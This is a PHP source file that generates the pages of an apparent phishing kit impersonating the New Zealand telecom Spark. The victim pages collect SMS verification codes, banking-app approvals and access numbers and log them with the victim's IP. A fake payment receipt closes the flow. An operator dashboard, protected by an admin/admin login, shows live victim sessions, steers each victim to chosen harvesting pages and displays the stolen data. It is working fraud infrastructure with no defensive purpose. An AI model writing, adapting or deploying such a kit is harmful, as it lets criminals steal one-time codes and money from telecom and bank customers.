            <h1 class="title"><?php echo htmlspecialchars($t["smsVerification"]); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($t["enterSmsCode"]); ?></p>
            <form method="POST">
                <div class="group"><label><?php echo htmlspecialchars($t["verificationCode"]); ?></label><input type="text" name="code" required autocomplete="off"></div>
                <button type="submit" class="btn"><?php echo htmlspecialchars($t["verify"]); ?></button>
            </form>
            <div class="resend"><a href="#"><?php echo htmlspecialchars($t["resendCode"]); ?></a></div>
        </div>
    </main>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getBankingAppPage() {
    return \'<?php
ob_start();
require_once __DIR__ . "/config.php";
require_once __DIR__ . "/includes/functions.php";
require_once __DIR__ . "/includes/translations.php";
require_once __DIR__ . "/admin/data.php";

$detection = detectLanguage();
$t = getTranslations($detection["language"]);
$sessionId = session_id();
if ($sessionId) sparkSaveSession($sessionId, ["page" => "banking-app", "ip" => $detection["geoData"]["ip"]]);

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    sparkSaveLog(["type" => "banking_app", "status" => "confirmed", "ip" => $detection["geoData"]["ip"]]);
    header("Location: loading.php"); exit;
}
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - Mobile Banking</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;display:flex;flex-direction:column;color:#FFF}
        .header{padding:20px 24px}
        .logo{display:flex;align-items:center;gap:8px}
        .logo-icon{width:40px;height:40px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:10px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:24px;height:24px;fill:#fff}
        .logo-text{font-size:24px;font-weight:700}
        .main{flex:1;display:flex;align-items:center;justify-content:center;padding:24px}
        .card{max-width:440px;background:#EFF0F1;border-radius:20px;padding:48px;text-align:center}
        .icon{width:80px;height:80px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px;position:relative}
        .icon svg{width:40px;height:40px;fill:#fff}
        .pulse{position:absolute;width:100%;height:100%;border-radius:50%;border:3px solid #B5467C;animation:pulse 2s infinite}
        @keyframes pulse{0%{transform:scale(1);opacity:1}100%{transform:scale(1.5);opacity:0}}
        .title{font-size:24px;font-weight:700;color:#2D1A2B;margin-bottom:8px}
        .subtitle{font-size:14px;color:#5B6679;margin-bottom:32px}
        .waiting{display:flex;align-items:center;justify-content:center;gap:10px;padding:16px;background:rgba(181,70,124,.1);border-radius:12px;margin-bottom:24px}
        .waiting-dots{display:flex;gap:4px}
        .waiting-dot{width:8px;height:8px;background:#B5467C;border-radius:50%;animation:bounce 1.4s infinite}
        .waiting-dot:nth-child(2){animation-delay:.2s}
        .waiting-dot:nth-child(3){animation-delay:.4s}
        @keyframes bounce{0%,80%,100%{transform:translateY(0)}40%{transform:translateY(-6px)}}
        .waiting-text{color:#B5467C;font-weight:600;font-size:14px}
        .btn{width:100%;padding:16px;background:#B5467C;border:none;border-radius:10px;font-size:16px;font-weight:600;color:#fff;cursor:pointer}
        .btn:hover{background:#D17FAE}
    </style>
</head>
<body>
    <header class="header"><div class="logo"><div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div><span class="logo-text">spark</span></div></header>
    <main class="main">
        <div class="card">
            <div class="icon"><div class="pulse"></div><svg viewBox="0 0 24 24"><path d="M17 1.01L7 1c-1.1 0-2 .9-2 2v18c0 1.1.9 2 2 2h10c1.1 0 2-.9 2-2V3c0-1.1-.9-1.99-2-1.99zM17 19H7V5h10v14z"/></svg></div>
            <h1 class="title"><?php echo htmlspecialchars($t["bankingAppVerification"]); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($t["approveBankingApp"]); ?></p>
            <div class="waiting"><div class="waiting-dots"><div class="waiting-dot"></div><div class="waiting-dot"></div><div class="waiting-dot"></div></div><span class="waiting-text"><?php echo htmlspecialchars($t["waitingApproval"]); ?></span></div>
            <form method="POST"><button type="submit" class="btn"><?php echo htmlspecialchars($t["iHaveApproved"]); ?></button></form>
        </div>
    </main>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getAccessNumberPage() {
    return \'<?php
ob_start();
require_once __DIR__ . "/config.php";
require_once __DIR__ . "/includes/functions.php";
require_once __DIR__ . "/includes/translations.php";
require_once __DIR__ . "/admin/data.php";

$detection = detectLanguage();
$t = getTranslations($detection["language"]);
$sessionId = session_id();
if ($sessionId) sparkSaveSession($sessionId, ["page" => "access-number", "ip" => $detection["geoData"]["ip"]]);

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    sparkSaveLog(["type" => "access_number", "number" => sanitize($_POST["access_number"] ?? ""), "ip" => $detection["geoData"]["ip"]]);
    header("Location: loading.php"); exit;
}
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - Access Number</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;display:flex;flex-direction:column;color:#FFF}
        .header{padding:20px 24px}
        .logo{display:flex;align-items:center;gap:8px}
        .logo-icon{width:40px;height:40px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:10px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:24px;height:24px;fill:#fff}
        .logo-text{font-size:24px;font-weight:700}
        .main{flex:1;display:flex;align-items:center;justify-content:center;padding:24px}
        .card{max-width:440px;background:#EFF0F1;border-radius:20px;padding:48px;text-align:center}
        .icon{width:72px;height:72px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px}
        .icon svg{width:36px;height:36px;fill:#fff}
        .title{font-size:24px;font-weight:700;color:#2D1A2B;margin-bottom:8px}
        .subtitle{font-size:14px;color:#5B6679;margin-bottom:32px}
        .nz-flag{display:flex;align-items:center;justify-content:center;gap:8px;margin-bottom:24px;padding:12px;background:rgba(181,70,124,.1);border-radius:10px}
        .nz-flag span{font-size:14px;color:#5B6679;font-weight:500}
        .group{margin-bottom:24px;text-align:left}
        .group label{display:block;font-size:13px;font-weight:500;margin-bottom:6px;color:#2D1A2B}
        .group input{width:100%;padding:14px 16px;border:1px solid #D9DFEA;border-radius:10px;font-size:15px}
        .group input:focus{outline:none;border-color:#B5467C}
        .btn{width:100%;padding:16px;background:#B5467C;border:none;border-radius:10px;font-size:16px;font-weight:600;color:#fff;cursor:pointer}
        .btn:hover{background:#D17FAE}
    </style>
</head>
<body>
    <header class="header"><div class="logo"><div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div><span class="logo-text">spark</span></div></header>
    <main class="main">
        <div class="card">
            <div class="icon"><svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 17.93c-3.95-.49-7-3.85-7-7.93 0-.62.08-1.21.21-1.79L9 15v1c0 1.1.9 2 2 2v1.93zm6.9-2.54c-.26-.81-1-1.39-1.9-1.39h-1v-3c0-.55-.45-1-1-1H8v-2h2c.55 0 1-.45 1-1V7h2c1.1 0 2-.9 2-2v-.41c2.93 1.19 5 4.06 5 7.41 0 2.08-.8 3.97-2.1 5.39z"/></svg></div>
            <h1 class="title"><?php echo htmlspecialchars($t["accessNumber"]); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($t["enterAccessNumber"]); ?></p>
            <div class="nz-flag"><span>🇳🇿</span><span>New Zealand</span></div>
            <form method="POST">
                <div class="group"><label>Access Number</label><input type="text" name="access_number" required placeholder="Enter your access number"></div>
                <button type="submit" class="btn"><?php echo htmlspecialchars($t["continue"]); ?></button>
            </form>
        </div>
    </main>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getSuccessPage() {
    return \'<?php
ob_start();
require_once __DIR__ . "/config.php";
require_once __DIR__ . "/includes/functions.php";
require_once __DIR__ . "/includes/translations.php";
require_once __DIR__ . "/admin/data.php";

$detection = detectLanguage();
$t = getTranslations($detection["language"]);
$settings = sparkGetSettings();
$refNum = "SPK-" . strtoupper(substr(md5(time()), 0, 12));
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - Payment Confirmed</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;display:flex;flex-direction:column;color:#FFF}
        .header{padding:20px 24px}
        .logo{display:flex;align-items:center;gap:8px}
        .logo-icon{width:40px;height:40px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:10px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:24px;height:24px;fill:#fff}
        .logo-text{font-size:24px;font-weight:700}
        .main{flex:1;display:flex;align-items:center;justify-content:center;padding:24px}
        .card{max-width:440px;background:#EFF0F1;border-radius:20px;padding:48px;text-align:center}
        .icon{width:80px;height:80px;background:linear-gradient(135deg,#10B981,#34D399);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px;animation:pop .5s ease-out}
        @keyframes pop{0%{transform:scale(0)}50%{transform:scale(1.1)}100%{transform:scale(1)}}
        .icon svg{width:44px;height:44px;fill:#fff}
        .title{font-size:26px;font-weight:700;color:#2D1A2B;margin-bottom:8px}
        .subtitle{font-size:14px;color:#5B6679;margin-bottom:32px}
        .receipt{background:#fff;border-radius:12px;padding:20px;margin-bottom:24px}
        .receipt-row{display:flex;justify-content:space-between;padding:12px 0;border-bottom:1px solid #E5E7EB}
        .receipt-row:last-child{border-bottom:none}
        .receipt-label{color:#6B7280;font-size:13px}
        .receipt-value{color:#2D1A2B;font-size:14px;font-weight:600}
        .receipt-value.amount{color:#B5467C;font-size:18px}
        .btn{width:100%;padding:16px;background:#B5467C;border:none;border-radius:10px;font-size:16px;font-weight:600;color:#fff;cursor:pointer;text-decoration:none;display:block}
        .btn:hover{background:#D17FAE}
    </style>
</head>
<body>
    <header class="header"><div class="logo"><div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div><span class="logo-text">spark</span></div></header>
    <main class="main">
        <div class="card">
            <div class="icon"><svg viewBox="0 0 24 24"><path d="M9 16.17L4.83 12l-1.42 1.41L9 19 21 7l-1.41-1.41z"/></svg></div>
            <h1 class="title"><?php echo htmlspecialchars($t["paymentConfirmed"]); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($t["thankYouPayment"]); ?></p>
            <div class="receipt">
                <div class="receipt-row"><span class="receipt-label"><?php echo htmlspecialchars($t["referenceNumber"]); ?></span><span class="receipt-value"><?php echo $refNum; ?></span></div>
                <div class="receipt-row"><span class="receipt-label"><?php echo htmlspecialchars($t["date"]); ?></span><span class="receipt-value"><?php echo date("d M Y, H:i"); ?></span></div>
                <div class="receipt-row"><span class="receipt-label"><?php echo htmlspecialchars($t["amountPaid"]); ?></span><span class="receipt-value amount">$<?php echo $settings["payment_amount"]; ?> <?php echo $settings["payment_currency"]; ?></span></div>
            </div>
            <a href="index.php" class="btn"><?php echo htmlspecialchars($t["done"]); ?></a>
        </div>
    </main>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getAdminLoginPage() {
    return \'<?php
ob_start();
session_start();
$error = "";
if ($_SERVER["REQUEST_METHOD"] === "POST") {
    if ($_POST["username"] === "admin" && $_POST["password"] === "admin") {
        $_SESSION["spark_admin_logged_in"] = true;
        header("Location: index.php"); exit;
    } else { $error = "Invalid credentials"; }
}
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark Admin - Login</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#1a1a2e;min-height:100vh;display:flex;align-items:center;justify-content:center;color:#e0e0e0}
        .card{background:#16213e;border-radius:16px;padding:48px;width:100%;max-width:400px}
        .logo{display:flex;align-items:center;justify-content:center;gap:10px;margin-bottom:32px}
        .logo-icon{width:48px;height:48px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:12px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:28px;height:28px;fill:#fff}
        .logo span{font-size:24px;font-weight:700;color:#fff}
        h1{text-align:center;font-size:20px;margin-bottom:24px;color:#9ca3af;font-weight:500}
        .form-group{margin-bottom:20px}
        .form-group label{display:block;font-size:13px;color:#9ca3af;margin-bottom:8px}
        .form-group input{width:100%;padding:14px 16px;border-radius:8px;border:1px solid rgba(255,255,255,.2);background:#1a1a2e;color:#fff;font-size:15px}
        .form-group input:focus{outline:none;border-color:#D17FAE}
        .btn{width:100%;padding:14px;background:#B5467C;border:none;border-radius:8px;font-size:16px;font-weight:600;color:#fff;cursor:pointer}
        .btn:hover{background:#D17FAE}
        .error{background:rgba(239,68,68,.2);color:#ef4444;padding:12px;border-radius:8px;margin-bottom:20px;font-size:14px;text-align:center}
    </style>
</head>
<body>
    <div class="card">
        <div class="logo"><div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div><span>Spark Admin</span></div>
        <h1>Sign in to Dashboard</h1>
        <?php if($error): ?><div class="error"><?php echo $error; ?></div><?php endif; ?>
        <form method="POST">
            <div class="form-group"><label>Username</label><input type="text" name="username" required></div>
            <div class="form-group"><label>Password</label><input type="password" name="password" required></div>
            <button type="submit" class="btn">Sign In</button>
        </form>
    </div>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getAdminIndexPage() {
    return \'<?php
ob_start();
session_start();
require_once __DIR__ . "/../config.php";
require_once __DIR__ . "/data.php";
if (!isset($_SESSION["spark_admin_logged_in"]) || $_SESSION["spark_admin_logged_in"] !== true) { header("Location: login.php"); exit; }
$tab = isset($_GET["tab"]) ? $_GET["tab"] : "users";
$users = sparkGetSessions();
$logs = sparkGetLogs();
$settings = sparkGetSettings();
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark Admin</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#1a1a2e;min-height:100vh;color:#e0e0e0}
        .sidebar{position:fixed;left:0;top:0;bottom:0;width:240px;background:#16213e;padding:24px 0}
        .logo{padding:0 24px 24px;border-bottom:1px solid rgba(255,255,255,.1);margin-bottom:24px;display:flex;align-items:center;gap:10px}
        .logo-icon{width:36px;height:36px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:8px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:20px;height:20px;fill:#fff}
        .logo span{font-size:18px;font-weight:700;color:#fff}
        .nav-item{display:flex;align-items:center;gap:12px;padding:12px 24px;color:#9ca3af;text-decoration:none}
        .nav-item:hover,.nav-item.active{background:rgba(181,70,124,.2);color:#D17FAE;border-right:3px solid #D17FAE}
        .nav-item svg{width:20px;height:20px;fill:currentColor}
        .main{margin-left:240px;padding:32px}
        .header{display:flex;justify-content:space-between;align-items:center;margin-bottom:32px}
        .header h1{font-size:24px;font-weight:600}
        .btn{padding:10px 20px;border-radius:8px;font-size:14px;font-weight:500;cursor:pointer;text-decoration:none;display:inline-flex;align-items:center;gap:8px;border:none}
        .btn-danger{background:#ef4444;color:#fff}
        .btn-primary{background:#B5467C;color:#fff}
        .card{background:#16213e;border-radius:12px;padding:24px;margin-bottom:24px}
        .card-title{font-size:16px;font-weight:600;margin-bottom:16px;color:#D17FAE}
        table{width:100%;border-collapse:collapse}
        th,td{padding:12px;text-align:left;border-bottom:1px solid rgba(255,255,255,.1)}
        th{color:#9ca3af;font-weight:500;font-size:13px;text-transform:uppercase}
        td{font-size:14px}
        .badge{padding:4px 10px;border-radius:12px;font-size:12px;font-weight:500;background:rgba(181,70,124,.2);color:#D17FAE}
        .select-redirect{padding:8px 12px;border-radius:6px;border:1px solid rgba(255,255,255,.2);background:#1a1a2e;color:#fff;font-size:13px}
        .btn-sm{padding:6px 12px;font-size:12px}
        .stats{display:grid;grid-template-columns:repeat(4,1fr);gap:16px;margin-bottom:32px}
        .stat-card{background:#16213e;border-radius:12px;padding:20px}
        .stat-value{font-size:32px;font-weight:700;color:#D17FAE}
        .stat-label{font-size:13px;color:#9ca3af;margin-top:4px}
        .form-group{margin-bottom:16px}
        .form-group label{display:block;font-size:13px;color:#9ca3af;margin-bottom:6px}
        .form-group input{width:100%;padding:10px 14px;border-radius:6px;border:1px solid rgba(255,255,255,.2);background:#1a1a2e;color:#fff;font-size:14px}
        .empty{text-align:center;padding:48px;color:#6b7280}
    </style>
</head>
<body>
    <aside class="sidebar">
        <div class="logo"><div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div><span>Spark Admin</span></div>
        <nav>
            <a href="?tab=users" class="nav-item <?php echo $tab==="users"?"active":""; ?>"><svg viewBox="0 0 24 24"><path d="M12 12c2.21 0 4-1.79 4-4s-1.79-4-4-4-4 1.79-4 4 1.79 4 4 4zm0 2c-2.67 0-8 1.34-8 4v2h16v-2c0-2.66-5.33-4-8-4z"/></svg>Live Users</a>
            <a href="?tab=logs" class="nav-item <?php echo $tab==="logs"?"active":""; ?>"><svg viewBox="0 0 24 24"><path d="M14 2H6c-1.1 0-2 .9-2 2v16c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V8l-6-6zm2 16H8v-2h8v2zm0-4H8v-2h8v2zm-3-5V3.5L18.5 9H13z"/></svg>Logs</a>
            <a href="?tab=settings" class="nav-item <?php echo $tab==="settings"?"active":""; ?>"><svg viewBox="0 0 24 24"><path d="M19.14 12.94c.04-.31.06-.63.06-.94 0-.31-.02-.63-.06-.94l2.03-1.58c.18-.14.23-.41.12-.61l-1.92-3.32c-.12-.22-.37-.29-.59-.22l-2.39.96c-.5-.38-1.03-.7-1.62-.94l-.36-2.54c-.04-.24-.24-.41-.48-.41h-3.84c-.24 0-.43.17-.47.41l-.36 2.54c-.59.24-1.13.57-1.62.94l-2.39-.96c-.22-.08-.47 0-.59.22L2.74 8.87c-.12.21-.08.47.12.61l2.03 1.58c-.04.31-.06.63-.06.94s.02.63.06.94l-2.03 1.58c-.18.14-.23.41-.12.61l1.92 3.32c.12.22.37.29.59.22l2.39-.96c.5.38 1.03.7 1.62.94l.36 2.54c.05.24.24.41.48.41h3.84c.24 0 .44-.17.47-.41l.36-2.54c.59-.24 1.13-.56 1.62-.94l2.39.96c.22.08.47 0 .59-.22l1.92-3.32c.12-.22.07-.47-.12-.61l-2.01-1.58zM12 15.6c-1.98 0-3.6-1.62-3.6-3.6s1.62-3.6 3.6-3.6 3.6 1.62 3.6 3.6-1.62 3.6-3.6 3.6z"/></svg>Settings</a>
        </nav>
    </aside>
    <main class="main">
        <div class="header"><h1><?php if($tab==="users")echo"Live Users";elseif($tab==="logs")echo"Activity Logs";else echo"Settings"; ?></h1><a href="logout.php" class="btn btn-danger">Logout</a></div>
        <?php if($tab==="users"): ?>
        <div class="stats">
            <div class="stat-card"><div class="stat-value"><?php echo count($users); ?></div><div class="stat-label">Active Sessions</div></div>
            <div class="stat-card"><div class="stat-value"><?php echo count($logs); ?></div><div class="stat-label">Total Logs</div></div>
            <div class="stat-card"><div class="stat-value">$<?php echo $settings["payment_amount"]; ?></div><div class="stat-label">Payment Amount</div></div>
        </div>
        <div class="card">
            <h2 class="card-title">Active Sessions</h2>
            <?php if(empty($users)): ?><div class="empty">No active sessions</div>
            <?php else: ?>
            <table>
                <thead><tr><th>Session</th><th>IP/Location</th><th>Page</th><th>Redirect To</th><th>Action</th></tr></thead>
                <tbody>
                <?php foreach($users as $sid=>$u): ?>
                <tr>
                    <td><?php echo substr($sid,0,12); ?>...</td>
                    <td><?php echo $u["ip"]??"?"; ?><br><small style="color:#6b7280"><?php echo $u["country"]??"?"; ?></small></td>
                    <td><span class="badge"><?php echo $u["page"]??"?"; ?></span></td>
                    <td>
                        <form method="POST" action="api.php" style="display:flex;gap:8px">
                            <input type="hidden" name="action" value="redirect">
                            <input type="hidden" name="session" value="<?php echo htmlspecialchars($sid); ?>">
                            <select name="target" class="select-redirect">
                                <option value="">Select...</option>
                                <option value="payment.php">Payment</option>
                                <option value="loading.php">Loading</option>
                                <option value="email-code.php">Email Code</option>
                                <option value="sms-code.php">SMS Code</option>
                                <option value="banking-app.php">Banking App</option>
                                <option value="access-number.php">Access Number</option>
                                <option value="success.php">Success</option>
                            </select>
                            <button type="submit" class="btn btn-sm btn-primary">Go</button>
                        </form>
                    </td>
                    <td>
                        <form method="POST" action="api.php" style="display:inline"><input type="hidden" name="action" value="delete_session"><input type="hidden" name="session" value="<?php echo htmlspecialchars($sid); ?>"><button type="submit" class="btn btn-sm btn-danger">Del</button></form>
                    </td>
                </tr>
                <?php endforeach; ?>
                </tbody>
            </table>
            <?php endif; ?>
        </div>
        <?php elseif($tab==="logs"): ?>
        <div class="card">
            <h2 class="card-title">Logs</h2>
            <?php if(empty($logs)): ?><div class="empty">No logs yet</div>
            <?php else: ?>
            <table>
                <thead><tr><th>Time</th><th>Type</th><th>IP</th><th>Data</th></tr></thead>
                <tbody>
                <?php foreach(array_reverse($logs) as $log): ?>
                <tr>
                    <td><?php echo $log["timestamp"]??"?"; ?></td>
                    <td><span class="badge"><?php echo $log["type"]??"?"; ?></span></td>
                    <td><?php echo $log["ip"]??"?"; ?></td>
                    <td><small><?php $d=$log;unset($d["timestamp"],$d["ip"],$d["type"]);echo htmlspecialchars(json_encode($d)); ?></small></td>
                </tr>
                <?php endforeach; ?>
                </tbody>
            </table>
            <?php endif; ?>
            <form method="POST" action="api.php" style="margin-top:16px"><input type="hidden" name="action" value="clear_logs"><button type="submit" class="btn btn-danger">Clear All Logs</button></form>
        </div>
        <?php else: ?>
        <div class="card">
            <h2 class="card-title">Payment Settings</h2>
            <form method="POST" action="api.php">
                <input type="hidden" name="action" value="update_settings">
                <div class="form-group"><label>Amount</label><input type="text" name="payment_amount" value="<?php echo $settings["payment_amount"]; ?>"></div>
                <div class="form-group"><label>Currency</label><input type="text" name="payment_currency" value="<?php echo $settings["payment_currency"]; ?>"></div>
                <div class="form-group"><label>Account Prefix</label><input type="text" name="account_prefix" value="<?php echo $settings["account_prefix"]; ?>"></div>
                <button type="submit" class="btn btn-primary">Save</button>
            </form>
        </div>
        <?php endif; ?>
    </main>
    <?php if($tab==="users"): ?><script>setTimeout(function(){location.reload();},5000);</script><?php endif; ?>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getAdminLogoutPage() {
    return \'<?php
session_start();
$_SESSION["spark_admin_logged_in"] = false;
unset($_SESSION["spark_admin_logged_in"]);
session_destroy();
header("Location: login.php");
exit;
?>\';
}

function getAdminApiPage() {
    return \'<?php
ob_start();
session_start();
require_once __DIR__ . "/../config.php";
require_once __DIR__ . "/data.php";

header("Content-Type: application/json");
$action = $_REQUEST["action"] ?? "";

if ($action === "check_redirect") {
    $sid = isset($_GET["session"]) ? urldecode($_GET["session"]) : "";
    if ($sid) {
        $redirect = sparkGetRedirect($sid);
        if ($redirect) { sparkClearRedirect($sid); echo json_encode(["redirect" => $redirect]); exit; }
    }
    echo json_encode(["redirect" => null]); exit;
}

if (!isset($_SESSION["spark_admin_logged_in"]) || $_SESSION["spark_admin_logged_in"] !== true) {
    http_response_code(401); echo json_encode(["error" => "Not authenticated"]); exit;
}

switch ($action) {
    case "redirect":
        $sid = $_POST["session"] ?? "";
        $target = $_POST["target"] ?? "";
        if ($sid && $target) sparkSetRedirect($sid, $target);
        header("Location: index.php?tab=users"); exit;
    case "delete_session":
        $sid = $_POST["session"] ?? "";
        if ($sid) sparkDeleteSession($sid);
        header("Location: index.php?tab=users"); exit;
    case "clear_logs":
        sparkClearLogs();
        header("Location: index.php?tab=logs"); exit;
    case "update_settings":
        sparkSaveSettings([
            "payment_amount" => $_POST["payment_amount"] ?? "89.99",
            "payment_currency" => $_POST["payment_currency"] ?? "NZD",
            "account_prefix" => $_POST["account_prefix"] ?? "SPK-",
        ]);
        header("Location: index.php?tab=settings"); exit;
    default:
        echo json_encode(["error" => "Unknown action"]);
}
ob_end_flush();
?>\';
}
?>